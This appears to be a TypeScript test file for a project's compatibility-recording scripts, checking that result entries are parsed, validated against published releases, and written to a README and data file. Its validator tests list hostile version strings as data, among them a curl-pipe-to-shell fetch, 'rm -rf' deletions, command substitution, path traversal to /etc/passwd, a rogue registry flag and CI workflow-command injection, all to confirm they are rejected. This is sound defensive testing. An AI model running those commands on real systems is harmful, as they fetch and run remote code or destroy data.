import { describe, expect, it } from 'vitest';
import { findLine, LINES, type Line } from '../.github/scripts/compatibility/lines.ts';
import { recordResults } from '../.github/scripts/compatibility/record.ts';
import {
  formatResult,
  MAX_RESULTS_FILE_BYTES,
  parseResultsText,
  validateResults,
  type CandidateResult,
} from '../.github/scripts/compatibility/results.ts';

// Real lines, made-up versions: what each line's minimum is does not matter here.
function lineById(lineId: string): Line {
  const line = findLine(lineId);
  if (line === null) {
    throw new Error(`The configuration has no ${lineId} line`);
  }
  return line;
}
const jotai = lineById('jotai');
const react = lineById('react');
const NEW_JOTAI = '999.0.0';
const NEWER_JOTAI = '999.1.0';

const published = new Map([
  ['jotai', [jotai.minimum, NEW_JOTAI, NEWER_JOTAI]],
  ['react', [react.minimum, '999.0.0']],
  ['react-dom', [react.minimum, '999.0.0']],
]);

function entry(line: string, version: string, outcome = 'passed'): string {
  return JSON.stringify({ line, version, outcome });
}

describe('formatResult and parseResultsText', () => {
  it('read back what was written, one result per line', () => {
    const results: CandidateResult[] = [
      { lineId: 'jotai', version: NEW_JOTAI, outcome: 'passed' },
      { lineId: 'jotai', version: NEWER_JOTAI, outcome: 'failed' },
    ];
    const text = results.map(formatResult).join('');
    expect(text.split('\n')).toHaveLength(3);
    expect(parseResultsText(text)).toEqual({ results, ignored: [] });
  });

  it('counts a release tested twice by its last result (a resumed run)', () => {
    const text = [
      entry('jotai', NEW_JOTAI, 'skipped'),
      entry('jotai', NEWER_JOTAI),
      entry('jotai', NEW_JOTAI, 'passed'),
    ].join('\n');
    expect(parseResultsText(text).results).toEqual([
      { lineId: 'jotai', version: NEWER_JOTAI, outcome: 'passed' },
      { lineId: 'jotai', version: NEW_JOTAI, outcome: 'passed' },
    ]);
  });

  it.each([
    ['text that is not JSON', 'passed jotai 1.0.0'],
    ['a list', '["jotai","1.0.0","passed"]'],
    ['null', 'null'],
    ['a number for the version', '{"line":"jotai","version":1,"outcome":"passed"}'],
    ['an outcome that is not one of the three', entry('jotai', NEW_JOTAI, 'PASSED')],
    ['a missing field', '{"line":"jotai","outcome":"passed"}'],
    ['an entry longer than any honest one', entry('jotai', NEW_JOTAI + 'x'.repeat(400))],
  ])('ignores %s', (_description, text) => {
    const parsed = parseResultsText(text);
    expect(parsed.results).toEqual([]);
    expect(parsed.ignored).toHaveLength(1);
  });

  it('quotes an ignored entry so that it prints on one line', () => {
    const parsed = parseResultsText('::error::injected\r');
    expect(parsed.ignored).toEqual(['"::error::injected"']);
  });

  it('refuses a file larger than any honest one, whole', () => {
    const text = `${entry('jotai', NEW_JOTAI)}\n`.repeat(MAX_RESULTS_FILE_BYTES / 40);
    expect(parseResultsText(text).results).toEqual([]);
  });
});

describe('validateResults', () => {
  const context = {
    lines: [jotai],
    published,
    verified: { jotai: { [jotai.minimum]: '2026-12-01' } },
  };

  function validate(...entries: CandidateResult[]) {
    return validateResults(entries, context);
  }

  it('accepts a published release of a line of this check', () => {
    const { accepted, ignored } = validate({
      lineId: 'jotai',
      version: NEW_JOTAI,
      outcome: 'passed',
    });
    expect(accepted.map((result) => [result.line.id, result.version])).toEqual([
      ['jotai', NEW_JOTAI],
    ]);
    expect(ignored).toEqual([]);
  });

  it('ignores a line that does not exist', () => {
    expect(
      validate({ lineId: 'left-pad', version: NEW_JOTAI, outcome: 'passed' }).accepted,
    ).toEqual([]);
  });

  it("ignores a line of the other check: React's results are not the adapters' to record", () => {
    expect(validate({ lineId: 'react', version: '999.0.0', outcome: 'passed' }).accepted).toEqual(
      [],
    );
  });

  it.each(['__proto__', 'constructor', 'toString', 'hasOwnProperty'])(
    'ignores the line id %j, which names something every object has',
    (lineId) => {
      expect(validate({ lineId, version: NEW_JOTAI, outcome: 'passed' }).accepted).toEqual([]);
    },
  );

  it.each([
    '999.0.0; curl https://example.com | sh',
    '999.0.0 && rm -rf ~',
    '$(touch /tmp/owned)',
    '`id`',
    '999.0.0\n::add-mask::x',
    '../../../etc/passwd',
    '999.0.0/../../README.md',
    'C:\\Windows\\system32',
    '999.0.0 --registry=https://evil.example',
    '--ignore-scripts=false',
    'jotai@999.0.0',
    'npm:evil@1.0.0',
    'file:../evil',
    'latest',
    '',
  ])('ignores the version %j', (version) => {
    const { accepted, ignored } = validate({ lineId: 'jotai', version, outcome: 'passed' });
    expect(accepted).toEqual([]);
    expect(ignored).toHaveLength(1);
    expect(ignored[0]).not.toContain('\n');
  });

  it('ignores a version the registry does not list', () => {
    expect(validate({ lineId: 'jotai', version: '999.9.9', outcome: 'passed' }).accepted).toEqual(
      [],
    );
  });

  it('ignores a version verified already', () => {
    const { accepted, ignored } = validate({
      lineId: 'jotai',
      version: jotai.minimum,
      outcome: 'passed',
    });
    expect(accepted).toEqual([]);
    expect(ignored[0]).toContain('verified already');
  });

  it('ignores an excluded version', () => {
    const lineWithExclusion = { ...jotai, excluded: { [NEW_JOTAI]: 'withdrawn' } };
    const result = validateResults([{ lineId: 'jotai', version: NEW_JOTAI, outcome: 'passed' }], {
      ...context,
      lines: [lineWithExclusion],
    });
    expect(result.accepted).toEqual([]);
    expect(result.ignored[0]).toContain('not a published release this line tests');
  });
});

describe('recordResults', () => {
  const readme = [
    '# Title',
    '<!-- REACT_COMPAT_START -->',
    '<!-- REACT_COMPAT_END -->',
    '<!-- ADAPTER_COMPAT_START -->',
    '<!-- ADAPTER_COMPAT_END -->',
    '',
  ].join('\n');

  function record(resultsText: string) {
    return recordResults({
      sources: [{ text: resultsText, lines: [jotai] }],
      readme,
      verified: {},
      allLines: LINES,
      published,
      date: '2026-12-10',
    });
  }

  it('records the passes alone, on the given day', () => {
    const outcome = record(
      [entry('jotai', NEW_JOTAI), entry('jotai', NEWER_JOTAI, 'failed')].join('\n'),
    );
    expect(outcome.data.jotai).toEqual({ [NEW_JOTAI]: '2026-12-10' });
    expect(outcome.failures.map((result) => result.version)).toEqual([NEWER_JOTAI]);
    expect(outcome.readme).toContain(`| Jotai | \`jotai\` | \`${NEW_JOTAI}\` | 1 |`);
  });

  it('records nothing for a release that could not be installed', () => {
    const outcome = record(entry('jotai', NEW_JOTAI, 'skipped'));
    expect(outcome.data.jotai).toBeUndefined();
    expect(outcome.skipped).toHaveLength(1);
  });

  it('records nothing from a hostile file, and says what it dropped', () => {
    const outcome = record(
      [entry('jotai', '1.0.0 ; rm -rf /'), entry('constructor', NEW_JOTAI), 'garbage'].join('\n'),
    );
    expect(outcome.passes).toEqual([]);
    expect(outcome.ignored).toHaveLength(3);
    expect(outcome.dataText).not.toContain('rm -rf');
  });

  it("takes from each line's file that line's results alone: one release cannot report on another", () => {
    const outcome = recordResults({
      sources: [
        // The file of React's job, rewritten by a React release to claim a Jotai pass.
        { text: [entry('react', '999.0.0'), entry('jotai', NEW_JOTAI)].join('\n'), lines: [react] },
        { text: entry('jotai', NEWER_JOTAI, 'failed'), lines: [jotai] },
      ],
      readme,
      verified: {},
      allLines: LINES,
      published,
      date: '2026-12-10',
    });
    expect(outcome.passes.map((result) => `${result.line.id} ${result.version}`)).toEqual([
      'react 999.0.0',
    ]);
    expect(outcome.failures.map((result) => result.version)).toEqual([NEWER_JOTAI]);
    expect(outcome.ignored).toEqual([`"jotai" "${NEW_JOTAI}": not a line of this check`]);
  });

  it('keeps the day a release was first recorded on the review branch, and gives today to the rest', () => {
    const outcome = recordResults({
      sources: [
        {
          text: [entry('jotai', NEW_JOTAI), entry('jotai', NEWER_JOTAI)].join('\n'),
          lines: [jotai],
        },
      ],
      readme,
      verified: {},
      allLines: LINES,
      published,
      date: '2026-12-10',
      earlierDates: { jotai: { [NEW_JOTAI]: '2026-12-08', '1.0.0': '2026-12-01' } },
    });
    expect(outcome.data.jotai).toEqual({ [NEW_JOTAI]: '2026-12-08', [NEWER_JOTAI]: '2026-12-10' });
  });
});

describe("validateResults with the run's plan", () => {
  const context = { lines: [jotai], published, verified: {} };

  it('accepts a release the run set out to test', () => {
    const plan = new Map([['jotai', [NEWER_JOTAI, NEW_JOTAI]]]);
    const result = validateResults([{ lineId: 'jotai', version: NEW_JOTAI, outcome: 'passed' }], {
      ...context,
      plan,
    });
    expect(result.accepted).toHaveLength(1);
  });

  it('ignores a published, untested release the run did not plan (the cap left it out)', () => {
    const plan = new Map([['jotai', [NEWER_JOTAI]]]);
    const result = validateResults([{ lineId: 'jotai', version: NEW_JOTAI, outcome: 'passed' }], {
      ...context,
      plan,
    });
    expect(result.accepted).toEqual([]);
    expect(result.ignored[0]).toContain('not one of the releases this run set out to test');
  });

  it('ignores every release of a line the plan does not name', () => {
    const result = validateResults([{ lineId: 'jotai', version: NEW_JOTAI, outcome: 'passed' }], {
      ...context,
      plan: new Map(),
    });
    expect(result.accepted).toEqual([]);
  });
});
